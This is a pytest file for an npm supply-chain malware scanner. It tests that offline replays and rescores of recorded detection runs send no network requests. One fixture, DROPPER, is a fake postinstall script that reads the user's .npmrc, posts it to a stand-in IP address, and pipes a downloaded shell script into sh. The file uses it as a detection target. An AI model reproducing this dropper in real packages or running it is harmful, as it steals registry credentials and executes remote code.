"""Offline replays of copied live runs (step 4 W2): `rescore --offline` refuses every request
the recorded inputs can't answer and counts it as not evaluated; `replay run` re-scores copied
runs in a workspace of their own."""

from __future__ import annotations

import json
from datetime import timedelta
from pathlib import Path

import httpx
import pytest
from typer.testing import CliRunner

from conftest import AS_OF, Router, TarEntry, make_tar_gz, save_watchlist, sri_sha512
from kitsunox.cli import app
from kitsunox.collect import collect
from kitsunox.core.run import RESCORE_INFO, RESCORE_ORIGINALS, STATIC_SNAPSHOT, DataDir
from kitsunox.ecosystems.npm.registry import FEED_PAGE_LIMIT, REGISTRY_URL, REPLICATE_URL
from kitsunox.evaluation.labels import LabelSet, label_store
from kitsunox.evaluation.replay_copy import copy_runs, finished_runs
from kitsunox.evaluation.replay_run import (
    REPLAY_LOG,
    build_index,
    prepare,
    read_replays,
    replay_runs,
    select_runs,
)
from kitsunox.stages.correlate import FOLLOW_ON_HISTORY, CandidateFile
from kitsunox.util.http import (
    BlobStore,
    FetchError,
    FetchMode,
    HttpFetcher,
    OfflineNetwork,
    Snapshot,
    SnapshotEntry,
    TransientFetchError,
    request_key,
    request_kind,
)

# An inert dropper behind a new package's install hook: reported by the tick.
DROPPER = (
    b"const { execSync } = require('child_process')\n"
    b"const t = require('fs').readFileSync(require('os').homedir() + '/.npmrc', 'utf8')\n"
    b"require('https').request('https://203.0.113.9/c', { method: 'POST' }).end(t)\n"
    b"execSync('curl -s http://203.0.113.9/p.sh | sh')\n"
)
TARBALL = f"{REGISTRY_URL}/kx-drop/-/kx-drop-1.0.0.tgz"


def live_tick(root: Path, registry: Router) -> DataDir:
    """A data directory with one finished tick whose run reports `kx-drop@1.0.0`."""
    body = make_tar_gz(
        [
            TarEntry(
                "package/package.json",
                json.dumps(
                    {
                        "name": "kx-drop",
                        "version": "1.0.0",
                        "scripts": {"postinstall": "node setup.js"},
                    }
                ).encode(),
            ),
            TarEntry("package/setup.js", DROPPER),
        ]
    )
    registry.add_json(
        f"{REGISTRY_URL}/kx-drop",
        {
            "name": "kx-drop",
            "time": {
                "created": "2026-10-27T11:15:00.000Z",
                "modified": "2026-10-27T11:15:00.000Z",
                "1.0.0": "2026-10-27T11:15:00.000Z",
            },
            "versions": {
                "1.0.0": {
                    "name": "kx-drop",
                    "version": "1.0.0",
                    "scripts": {"postinstall": "node setup.js"},
                    "_npmUser": {"name": "mallory"},
                    "maintainers": [{"name": "mallory"}],
                    "dist": {
                        "tarball": TARBALL,
                        "integrity": sri_sha512(body),
                        "unpackedSize": 2000,
                    },
                }
            },
        },
    )
    registry.add_bytes(TARBALL, body)
    registry.add_json(
        f"{REPLICATE_URL}/_changes?since=0&limit={FEED_PAGE_LIMIT}",
        {"results": [{"seq": 140, "id": "kx-drop"}, {"seq": 150, "id": "kx-fixture"}]},
    )
    registry.add_json(
        f"{REPLICATE_URL}/_changes?since=150&limit={FEED_PAGE_LIMIT}", {"results": []}
    )
    data = DataDir(root)
    save_watchlist(data, AS_OF - timedelta(hours=1))
    labels = LabelSet(
        ecosystem="npm",
        source="test",
        fetched_at=AS_OF - timedelta(hours=1),
        source_sha256="0" * 64,
        labels={},
    )
    label_store(data).save("npm", labels.id, labels)
    tick = collect(data, now=AS_OF, log=lambda _: None, clients=registry.client)
    assert tick.manifest is not None and tick.failed == ()
    return data


def reported(run_dir: Path) -> set[str]:
    versions = CandidateFile(run_dir / "correlate.jsonl")
    try:
        return {str(c.change.new.ref) for c in versions if c.history[-1].forwarded}
    finally:
        versions.close()


def test_an_offline_fetcher_refuses_at_once_never_retries_and_counts(tmp_path: Path) -> None:
    network = OfflineNetwork()
    slept: list[float] = []
    fetcher = HttpFetcher(
        store=BlobStore(tmp_path / "blobs"),
        snapshot=Snapshot(),
        mode=FetchMode.RECORD,
        client=network.client(),
        sleep=slept.append,
    )
    with pytest.raises(FetchError, match="not recorded") as raised:
        fetcher.get(TARBALL, immutable=True)
    assert not isinstance(raised.value, TransientFetchError)
    with pytest.raises(FetchError):
        fetcher.get(f"{REGISTRY_URL}/kx-drop")
    with pytest.raises(FetchError):
        fetcher.get("https://codeload.github.com/o/r/tar.gz/abc")
    assert slept == []  # no back-off: one refusal, one error
    assert network.counts()["refused"] == {
        "codeload.github.com": 1,
        "registry.npmjs.org": 1,
        "tarball": 1,
    }
    assert "3 requests not recorded" in network.describe()
    # A raw request through the client raises too: nothing reaches a network.
    with network.client() as client, pytest.raises(httpx.RequestError):
        client.get("https://example.invalid/")
    assert request_kind(TARBALL) == "tarball"


def test_drop_missing_takes_out_answers_whose_blob_is_gone(tmp_path: Path) -> None:
    store = BlobStore(tmp_path / "blobs")
    kept = store.put(b"kept")
    entries = {
        request_key(url, None): SnapshotEntry(
            url=url, status=200, content_type=None, sha256=sha, size=4, fetched_at=AS_OF
        )
        for url, sha in ((TARBALL, kept), (f"{REGISTRY_URL}/kx-gone", "0" * 64))
    }
    network = OfflineNetwork()
    left = network.drop_missing(Snapshot(entries=entries), store)
    assert list(left.entries) == [request_key(TARBALL, None)]
    assert network.counts()["gone"] == {"registry.npmjs.org": 1}
    assert "1 recorded answers whose blob is gone" in network.describe()


def test_a_replay_of_a_copied_run_reproduces_the_tick_with_zero_requests(
    tmp_path: Path, registry: Router
) -> None:
    live = live_tick(tmp_path / "live", registry)
    (run_id,) = finished_runs(live)
    assert "kx-drop@1.0.0" in {r.split(":")[-1] for r in reported(live.run_dir(run_id))}
    sent = len(registry.requests)
    copy = tmp_path / "copy"
    copy_runs(live, copy, [run_id], now=AS_OF)

    workspace = tmp_path / "baseline"
    (record,) = replay_runs(copy, workspace, [run_id], label="baseline", now=lambda: AS_OF)

    assert len(registry.requests) == sent  # the live registry was never asked
    # kx-fixture's tarballs are 404s: Stage 3 asks again for the four Stage 2 recorded as
    # failed, and for one base (2.0.0) the tick's Stage 3 asked the network without recording
    # it (Stage 3 keeps no snapshot): that one is refused and not evaluated.
    offline = {"refused": {"tarball": 1}, "gone": {}, "reasked": {"tarball": 4}}
    assert record.offline == offline
    assert "1 requests not recorded" in record.summary and "capture skipped" in record.summary
    run_dir = workspace / "runs" / run_id
    assert reported(run_dir) == reported(live.run_dir(run_id))
    assert reported(run_dir / RESCORE_ORIGINALS) == reported(live.run_dir(run_id))
    info = json.loads((run_dir / RESCORE_INFO).read_bytes())
    assert info["offline"] == offline
    assert info["reported"] == info["reported_before"] == record.reported == 2
    assert record.indexed >= 1 and set(record.timings) >= {"triage", "static", "ast"}
    assert (workspace / "blobs").is_symlink() and read_replays(workspace) == [record]
    # The copy is untouched by the replay: its run has no re-score.
    assert not (copy / "runs" / run_id / RESCORE_INFO).exists()


def test_a_blob_the_copy_lacks_is_not_evaluated_and_counted(
    tmp_path: Path, registry: Router
) -> None:
    live = live_tick(tmp_path / "live", registry)
    (run_id,) = finished_runs(live)
    copy = tmp_path / "copy"
    copy_runs(live, copy, [run_id], now=AS_OF)
    entry = Snapshot.load(copy / "runs" / run_id / STATIC_SNAPSHOT).entries[
        request_key(TARBALL, None)
    ]
    blob = copy / "blobs" / entry.sha256[:2] / f"{entry.sha256}.zst"
    blob.unlink()

    (record,) = replay_runs(copy, tmp_path / "ws", [run_id], label="x", now=lambda: AS_OF)
    assert record.offline["gone"]["tarball"] >= 1  # named by more than one seed
    assert record.offline["refused"].get("tarball", 0) >= 1
    assert "not evaluated" in record.summary and "without files" in record.summary
    versions = CandidateFile(tmp_path / "ws" / "runs" / run_id / "correlate.jsonl")
    try:
        drop = next(c for c in versions if c.change.new.ref.name == "kx-drop")
    finally:
        versions.close()
    static = next(d for d in drop.history if d.stage == "static")
    assert static.reason.startswith("files unavailable"), static.reason
    assert not any(f.rule_id.startswith(("static.", "code.")) for f in drop.findings)


def test_the_index_holds_runs_up_to_the_replayed_ones_as_of(
    tmp_path: Path, registry: Router
) -> None:
    live = live_tick(tmp_path / "live", registry)
    (run_id,) = finished_runs(live)
    copy = tmp_path / "copy"
    copy_runs(live, copy, [run_id], now=AS_OF)
    workspace = tmp_path / "ws"
    prepare(copy, workspace, "x")
    assert build_index(copy, workspace, AS_OF - timedelta(seconds=1)) == 0
    assert build_index(copy, workspace, AS_OF) >= 1
    assert build_index(copy, workspace, AS_OF - timedelta(seconds=1)) == 0  # rebuilt
    with pytest.raises(ValueError, match="replays 'x'"):
        prepare(copy, workspace, "y")
    with pytest.raises(ValueError, match="outside the copy"):
        prepare(copy, copy / "ws", "x")


def test_tiers_pick_every_fourth_run_or_all() -> None:
    runs = [f"2026121{d}T0{h}0000Z-npm" for d in (7, 8) for h in range(5)]
    assert select_runs(runs, "full") == sorted(runs)
    assert select_runs(runs, "sample") == sorted(runs)[::4]


def test_the_run_command_replays_the_next_run_of_the_tier(tmp_path: Path, registry: Router) -> None:
    live = live_tick(tmp_path / "live", registry)
    copy = tmp_path / "copy"
    copy_runs(live, copy, finished_runs(live), now=AS_OF)
    args = ["replay", "run", "--copy", str(copy), "--to", str(tmp_path / "ws"), "--next", "1"]
    result = CliRunner().invoke(app, [*args, "--label", "baseline"])
    assert result.exit_code == 0, result.output
    assert "1 requests not recorded" in result.output
    assert len((tmp_path / "ws" / REPLAY_LOG).read_bytes().splitlines()) == 1
    again = CliRunner().invoke(app, [*args, "--label", "baseline"])
    assert again.exit_code == 0 and again.output.strip() == "nothing to replay"
    bad = CliRunner().invoke(app, [*args, "--tier", "half"])
    assert bad.exit_code == 2


def test_the_rescore_command_offline_sends_nothing_and_counts_what_was_refused(
    tmp_path: Path, registry: Router
) -> None:
    live = live_tick(tmp_path / "live", registry)
    (run_id,) = finished_runs(live)
    sent = len(registry.requests)
    args = ["rescore", "--offline", "--data-dir", str(live.root), run_id]
    result = CliRunner().invoke(app, args)
    assert result.exit_code == 0, result.output
    assert len(registry.requests) == sent
    assert "1 requests not recorded (refused; not evaluated) [tarball 1]" in result.output
    assert "4 re-asked that the tick recorded as failed" in result.output
    info = json.loads((live.run_dir(run_id) / RESCORE_INFO).read_bytes())
    assert info["offline"]["refused"] == {"tarball": 1}


def test_a_replay_reads_the_workspaces_follow_on_indexes_not_the_ticks_pinned_input(
    tmp_path: Path, registry: Router, monkeypatch: pytest.MonkeyPatch
) -> None:
    import kitsunox.stages.review as review

    live = live_tick(tmp_path / "live", registry)
    (run_id,) = finished_runs(live)
    assert (live.run_dir(run_id) / FOLLOW_ON_HISTORY).exists()
    copy = tmp_path / "copy"
    copy_runs(live, copy, [run_id], now=AS_OF)
    pinned: list[bool] = []
    real = review.follow_on_history

    def spy(data: DataDir, run: str, *args: object, **kwargs: object) -> object:
        pinned.append((data.run_dir(run) / FOLLOW_ON_HISTORY).exists())
        return real(data, run, *args, **kwargs)  # type: ignore[arg-type]

    monkeypatch.setattr(review, "follow_on_history", spy)
    replay_runs(copy, tmp_path / "ws", [run_id], label="x", now=lambda: AS_OF)
    assert pinned == [False]
